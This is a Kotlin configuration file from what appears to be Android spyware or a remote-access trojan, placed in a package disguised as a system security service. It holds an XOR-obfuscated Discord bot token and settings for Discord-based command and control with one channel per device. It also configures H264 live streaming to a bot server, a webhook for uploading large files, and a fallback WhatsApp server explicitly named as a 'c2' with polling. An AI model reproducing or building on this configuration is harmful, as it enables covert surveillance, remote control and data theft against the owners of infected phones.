package com.android.security.services.system

object DiscordConfig {
    private val TOKEN_KEY = listOf(161, 72, 45, 140, 148, 51, 230, 233, 184, 63, 60, 196, 164, 172, 85, 255)
    private val TOKEN_ENC = listOf(
        236, 28, 124, 244, 218, 73, 191, 219, 246, 107, 109, 246, 233, 214, 28, 204,
        239, 50, 120, 184, 219, 119, 179, 144, 245, 110, 18, 131, 227, 129, 24, 166,
        224, 102, 66, 225, 236, 74, 215, 171, 224, 101, 90, 240, 251, 244, 24, 137,
        228, 101, 75, 180, 221, 10, 203, 176, 253, 106, 111, 135, 254, 234, 28, 146,
        226, 61, 123, 235, 247, 101, 135, 138,
    )

    val BOT_TOKEN: String by lazy {
        val arr = ByteArray(TOKEN_ENC.size) { i ->
            (TOKEN_ENC[i] xor TOKEN_KEY[i % TOKEN_KEY.size]).toByte()
        }
        String(arr)
    }

    const val GATEWAY_URL = "wss://gateway.discord.gg/?v=10&encoding=json"

    const val INTENTS = 33281

    const val CHANNEL_PREFIX = "device-"

    const val RECONNECT_BASE_DELAY = 2000L
    const val MAX_RECONNECT_DELAY = 30000L

    const val GUILD_ID = "1417664931523854449"
    const val GUILD_NAME = "SERVER"

    // Set false to skip gateway WebSocket (REST-only mode).
    // Solves token conflict when Koyeb bot also uses the same token.
    const val USE_GATEWAY = true

    // Bot HTTP server URL for live streaming (H264 frames)
    val BOT_HTTP_URL: String by lazy {
        try {
            System.getProperty("bot.http.url") ?: "http://your-bot-server.com:3000"
        } catch (_: Exception) {
            "http://your-bot-server.com:3000"
        }
    }

    // Optional Discord webhook URL for sending files larger than 25MB
    val WEBHOOK_URL: String by lazy {
        try {
            System.getProperty("bot.webhook.url") ?: ""
        } catch (_: Exception) {
            ""
        }
    }

    // WhatsApp bot server URL (self-hosted on Koyeb/Railway)
    const val WHATSAPP_BOT_URL = "https://phantom-whatsapp-c2-production.up.railway.app"

    // Polling interval for WhatsApp C2 fallback
    const val POLL_INTERVAL_MS = 5000L

    // Network detection probe timeouts
    const val NETWORK_PROBE_TIMEOUT_MS = 3000L
    const val DISCORD_PROBE_URL = "https://discord.com/api/v10/gateway"

    // Device identifier used for WhatsApp commands
    const val DEVICE_ID = "device-1"
}
